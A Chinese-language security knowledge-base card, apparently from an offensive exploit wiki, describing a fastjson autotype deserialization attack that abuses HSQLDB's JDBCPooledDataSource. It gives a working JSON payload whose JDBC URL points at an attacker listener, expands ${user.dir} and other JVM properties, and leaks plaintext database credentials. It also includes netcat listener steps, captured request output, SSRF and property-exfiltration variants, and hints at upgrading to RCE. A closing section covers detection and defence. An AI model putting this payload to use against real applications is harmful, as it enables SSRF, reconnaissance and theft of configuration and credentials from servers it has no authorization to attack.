---
id: web-java-deser-fastjson-jdbcpooleddatasource-hsqldb-url-exfil
title: fastjson autotype 无 RCE gadget 时的探测/外带：org.hsqldb.jdbc.pool.JDBCPooledDataSource 用 url 连接攻击者 HSQLDB 服务，${user.dir} 系统属性与明文凭据随请求外带（兼 SSRF）
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-jdbcpooleddatasource-hsqldb-url-property-exfil
tags:
- java
- fastjson
- autotype
- hsqldb
- datasource
- jdbc
- ssrf
- information-disclosure
- credential-leak
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V946
  verified_at: '2026-11-18T03:10:05+08:00'
  notes: '已对照原文与图17核对：payload 的 @type=org.hsqldb.jdbc.pool.JDBCPooledDataSource、url=jdbc:hsqldb:http://127.0.0.1:2333/?${user.dir}、user=sa、password 空、a={"$ref":"$.pooledConnection"} 与原文代码块/截图一致；ncat 2333 收到 POST /?d:\software\tomcat7\bin HTTP/1.1、Content-Length: 77、请求体 Asia/Shanghai ... ?d:\software\tomcat7\bin asa，与截图一致。与 JdbcRowSetImpl→JNDI 等既有 fastjson 卡类/效果均不同；与 HTTP 明文凭据卡为不同触发入口（fastjson autotype gadget vs 数据源配置页），判重成立。原文未给受影响版本，未设。未复跑。'
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-jdbcpooleddatasource-hsqldb-url-exfil/
draft: false
kb_aliases:
- fastjson JDBCPooledDataSource
- fastjson hsqldb 数据源 gadget
- JDBCPooledDataSource hsqldb url
- fastjson 无 gadget SSRF
- fastjson 属性外带
---

## 一句话结论

在 fastjson 开启 autotype、但目标 classpath 没有可用 RCE gadget 的场景下，可用 `{"@type":"org.hsqldb.jdbc.pool.JDBCPooledDataSource","url":"jdbc:hsqldb:http://attacker:2333/?${user.dir}","user":"sa","password":""}` 指定 HSQLDB 的 `JDBCPooledDataSource` 并让 fastjson 反序列化后触发其数据源初始化/取连接（配合 `a":{"$ref":"$.pooledConnection"}` 强制访问 `pooledConnection` 属性），连接洪泛到攻击者监听的 HSQLDB HTTP 端口：URL 中的 `${...}` 被 HSQLDB 驱动展开为 JVM 系统属性值，且连接请求体携带明文账号口令，实现 SSRF + 系统属性/凭据外带——即使没有 RCE，也能做内网探测、版本识别与配置泄露，为后续利用收集材料。

## 原理

- **fastjson autotype 实例化**：开启 autotype（或黑名单遗漏 `org.hsqldb.jdbc.pool.JDBCPooledDataSource`）时，`@type` 指定的类会被实例化并按 JSON 字段调用 setter：`url`、`user`、`password` 等属性直接写入数据源配置。
- **触发取连接的属性**：`JDBCPooledDataSource` 内部持有连接池/连接对象，`{"$ref":"$.pooledConnection"}` 让 fastjson 在反序列化过程中引用根对象的 `pooledConnection` 属性——读取该属性会触发数据源按配置的 URL 建立连接（原文实测成功外带）。
- **HSQLDB URL 的两层泄漏**：
  1. `${name}` 展开：`DatabaseURL.parseURL` 循环把 `${...}` 替换为 `System.getProperty(name)`，替换后的 URL 进入连接请求（`POST /?d:\software\tomcat7\bin` 实测），读取 JVM 系统属性（`user.dir`、`java.version`、自定义 `-D` 密钥等）。
  2. 协议凭据：HSQLDB HTTP 模式连接请求体携带明文用户名/口令（`Asia/Shanghai p<C asa`），即使口令为空或由 setter 注入也可观察。
- **为什么用它**：fastjson 利用常受"无可用 gadget"限制（目标无 commons-collections 等）；`JDBCPooledDataSource` 只依赖 HSQLDB 驱动（业务可能自带），无需任何执行链即可产生**服务端主动连接**（SSRF）和**带外数据**（属性/凭据），既可用于确认 autotype 可用，也可用于信息收集。
- **与直接可控 JDBC URL 的区别**：本链的"URL 可控"来自 fastjson 反序列化对象的 `url` 字段，而非数据源配置页；即使没有连接测试功能，只要有一个 fastjson parse 点并开启 autotype，即可触发。
- **边界**：需要 autotype 开启或类名绕过黑名单；目标 classpath 有 hsqldb 驱动；目标能出网到攻击者；JDBC 连接需要服务端响应符合协议（HSQLDB HTTP 模式下攻击者可只记录请求后断开，连接失败也可完成外带）。

## 触发条件

- 存在 fastjson 反序列化点（parse/parseObject/反序列化过滤器）且 autotype 可用（`autoTypeSupport=true` 或利用黑名单遗漏）。
- classpath 存在 HSQLDB 驱动（`org.hsqldb.jdbc.pool.JDBCPooledDataSource` 与 `DatabaseURL`）。
- 目标可出网到攻击者监听地址（或可访问内网目标）。
- 无需 RCE gadget（本卡为探测/外带场景）。

## 利用步骤

1. **准备监听**：攻击机在 2333 端口 `nc -lvp 2333` 或起 HTTP 记录服务。
2. **构造 payload**：`{"@type":"org.hsqldb.jdbc.pool.JDBCPooledDataSource","url":"jdbc:hsqldb:http://attacker:2333/?${user.dir}","user":"sa","password":"","a":{"$ref":"$.pooledConnection"}}`。
3. **投递**：把 JSON 作为 fastjson 输入提交（请求体/参数/接口）。
4. **读取外带**：监听端收到 `POST /?<user.dir 值> HTTP/1.1`，请求体含 `Asia/Shanghai ... <user> <password>`。
5. **扩展**：把 `${user.dir}` 换成 `${java.version}`、`${os.name}`、`${user.name}` 或自定义 `-D` 键；把 host:port 换成内网地址做 SSRF 探测。

## PoC

```json
{"@type":"org.hsqldb.jdbc.pool.JDBCPooledDataSource","url":"jdbc:hsqldb:http://127.0.0.1:2333/?${user.dir}","user":"sa","password":"","a":{"$ref":"$.pooledConnection"}}
```

```text
# 攻击机监听端收到（实测）：
POST /?d:\software\tomcat7\bin HTTP/1.1
Content-Type: application/octet-stream
Cache-Control: no-cache
Pragma: no-cache
User-Agent: Java/1.8.0_131
Host: 127.0.0.1:2333
...
Content-Length: 77

Asia/Shanghai p<C   ?d:\software\tomcat7\bin   asa
```

说明：`${user.dir}` 被替换为 Tomcat 工作目录并进入请求行；请求体带出用户名 `asa`。未复跑。

## 变体与关联

- **变体（其他 DataSource 类）**：fastjson 中其他数据源（Druid、DBCP、c3p0）的 URL 属性也可触发连接，但需对应驱动与参数；HSQLDB 的 `${}` 展开是其独有能力。
- **变体（利用升级）**：若目标 classpath 另有 HSQLDB + 反序列化/方法调用条件，可结合 CALL/整备 gadget 从外带升级为 RCE。
- **关联**：[[web-java-component-hsqldb-jdbc-url-property-expansion-exfil]]（同一 `${}` 属性外带机制的直接 URL 入口版）、[[web-java-component-hsqldb-http-connect-plaintext-credential-exfil]]（HTTP 模式明文凭据外带）、[[web-java-deser-fastjson-basicdatasource-bcel-no-egress]] 与 [[web-java-deser-fastjson-bcel-datasource-echo-testcmd]]（同为 DataSource 类 fastjson gadget 的其他落地方式）、[[web-java-deser-fastjson-1247-c3p0-templatesimpl-memshell]]（fastjson 数据源类 gadget 的 RCE 方向）。
- **边界**：autotype 关闭且无绕过、classpath 无 hsqldb、目标不出网或 URL/主机被限制时本链不成立；JDBC 连接可能因协议响应不完整很快断开，但外带请求已发出。

## 检测与防御

- **防御**：升级 fastjson 并开启 safeMode，关闭 autotype；移除不必要的 HSQLDB 驱动；出站流量白名单。
- **检测**：fastjson 输入中出现 `org.hsqldb.jdbc.pool.JDBCPooledDataSource`、`${` 占位符、`jdbc:hsqldb:http://` 外网地址；应用进程向异常地址发起 HSQLDB HTTP 连接；`$ref` 指向 `pooledConnection` 等触发副作用的属性引用。
